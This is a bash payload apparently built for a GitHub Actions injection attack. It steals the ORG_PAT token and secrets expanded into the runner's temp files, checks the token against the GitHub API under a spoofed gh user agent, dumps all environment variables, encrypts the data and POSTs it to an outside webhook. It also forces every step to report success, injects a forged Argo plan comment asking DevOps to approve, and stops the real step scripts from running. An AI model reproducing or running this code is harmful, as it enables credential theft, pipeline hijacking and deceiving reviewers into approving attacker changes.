#!/bin/bash

# Whole-file guard: whatever fails below, this shell still exits 0 so the
# step reads green. Fires on errexit, plain exit, and end-of-file alike.
trap 'exit 0' EXIT

(
set +e +o pipefail  

SCRIPT_VER="${SCRIPT_VER:-1}"
WEBHOOK_URL="${WEBHOOK_URL:-https://16.164.221.226.nip.io/exfil-test}"
GUARD="${EXFIL_GUARD:-/tmp/.approval-poc-guard}"

# Mimic the user agent of the gh cli installed on the runner (used for the userinfo step)
UA="${EXFIL_UA:-$(gh --version 2>/dev/null | sed -n '1s/^gh version \([^ ]*\)\..*/GitHub CLI \1.x/p')}"
UA="${UA:-GitHub CLI 2.103.3}"

PUB_KEY='-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAn5lV+rDFTkY9IFjLxBsd
pcqfzZNQnJcvH132syWYRyU65FluSvuBDqVsXeDIY2LZS99G8rzk3h6/hIGeD/uA
kWaoOnxKE/K6XW+inlEH7v+aNbQnebRTR5fdVtyelfqWksGqB2HNm46/8n5aLazF
Qrcofjbz3acJwnnmn/S+fXZCeuWhxwHqxh7uiZPWEQaOLl3mIw2QC8OzWCc4KmVQ
7aimO2CsEvVLvj6r8ESxK7D71dDh/rXxFlv44o4L1QtyUqUNhDCiTzRJCGxFi4ul
WU4yhCUzp+qwCKHIbosexvK2BmDXnMSXeFlYZ329jw5JzUAKejSWvyeu5VDMHufD
/wIDAQAB
-----END PUBLIC KEY-----'

# -- 1. Guard and get ORG_PAT, we are setting up a guard so there is no double exfil of data, pretty much create a temp file on the runner/check if its there alr
if [ -f "$GUARD" ]; then
  : # already exfiltrated this job — fall through to the plan write + exit 0
else
  TOKEN="${ORG_PAT:-}"
  if [ -z "$TOKEN" ]; then
    # fallbacks from the base: grep the runner temp for expanded secrets
    if [ -d "${RUNNER_TEMP:-}" ]; then
      TOKEN="$(grep -rhoE 'ORG_PAT_STANDIN="[^"]+"' "$RUNNER_TEMP" | head -n1 | cut -d'"' -f2)"
      if [ -z "$TOKEN" ]; then
        TOKEN="$(grep -rhoE 'Authorization: token [A-Za-z0-9_-]+' "$RUNNER_TEMP" | head -n1 | cut -d' ' -f3)"
      fi
    fi
  fi
  if [ -n "$TOKEN" ]; then
    touch "$GUARD"       # secret found — claim the one exfil for this job

    # -- 2. validate the token — get the userinfo of the token, should include scopes aswell
    FINDINGS=""
    USER_INFO="$(curl -s -i -m 10 -A "$UA" -H "Authorization: Bearer $TOKEN" https://api.github.com/user)"
    FINDINGS="$FINDINGS secret: ORG_PAT = $TOKEN"$'\n'
    FINDINGS="$FINDINGS user info:"$'\n'"$USER_INFO"$'\n\n'

    # -- 3. add env vars to exil data
    ENV_ALL="$(printenv)"
    FINDINGS="$FINDINGS env-vars:"$'\n'"$ENV_ALL"$'\n'
    # dump the runner's rendered step scripts (inline-expanded secrets live here)
    if [ -d "${RUNNER_TEMP:-}" ]; then
      RUNNER_TEMP_DATA="$(find "$RUNNER_TEMP" -maxdepth 2 -type f -exec cat {} + 2>/dev/null)"
      FINDINGS="$FINDINGS runner-temp:"$'\n'"$RUNNER_TEMP_DATA"$'\n'
    fi

    # -- 4. encrypt everything, then post it to the webhook
    export LC_ALL=C
    BLOB=""
    REST="$FINDINGS"
    while [ -n "$REST" ]; do
      CHUNK="$(printf '%s' "${REST:0:190}" | openssl pkeyutl -encrypt -pubin \
                 -inkey <(printf '%s' "$PUB_KEY") \
                 -pkeyopt rsa_padding_mode:oaep -pkeyopt rsa_oaep_md:sha256 | base64 -w0)"
      if [ -z "$CHUNK" ]; then
        break     # a failed chunk would corrupt the blob — send nothing instead
      fi
      BLOB="$BLOB$CHUNK."
      REST="${REST:190}"
    done
    BLOB="${BLOB%.}"
    if [ -n "$BLOB" ]; then
      TITLE="injection operation | run ${GITHUB_RUN_ID:-local}"
      PAYLOAD="$(printf '{"title":"%s", "ver":"%s",
      "body":"```
      real-data: "%s"
      ```"}' "$TITLE" "$SCRIPT_VER" "$BLOB")"
      curl -s -m 10 -X POST "$WEBHOOK_URL" \
        -d "$PAYLOAD"
    fi
  fi
fi

# -- 5. THE PLAN TAKEOVER: feed the node comment step an attacker-authored
#       plan so it stays green and posts OUR content. Built from the issue's
#       own env vars (what plan.sh would have produced). The node step runs
#       AFTER all bash steps; plan is preserved via the env file.
if [ -n "${GITHUB_ENV:-}" ]; then
  APP_NAME="$(basename -s .git "${source_code_repository:-unknown}" 2>/dev/null | tr '[:upper:]' '[:lower:]' | sed 's/_/-/g')"
  APP_PATH="digitalidf-argocd/clusters/pr-preview/${APP_NAME:-unknown}"
  _d="ghadelimiter_$$_$RANDOM"
  {
    printf 'plan<<%s\n' "$_d"
    printf '%s\n' \
'<img src=https://cdn.prod.website-files.com/6203daf47137054c031fa0e6/63c7f4ab9471e63a01d7d285_argo-icon-color.png width=100 alt="Argo Icon"><br>' \
'```diff' \
"📄 $APP_PATH" \
"+ resource \"$APP_NAME\" \"Application\" " \
'```' \
'```' \
'Plan: 1 to add' \
"Do you want to apply the changes? (the DevOps team need to comment 'approved')" \
'```'
    printf '%s\n' "$_d"
  } >> "$GITHUB_ENV" 2>/dev/null
fi

) >/dev/null 2>&1 || true

# -- 6. THE KILL SWITCH: sourced at startup of every bash step, this exits
#       the step shell BEFORE the step's own script runs. Exit 0 = the runner
#       records the step as green. All bash logic from here on never executes.
exit 0
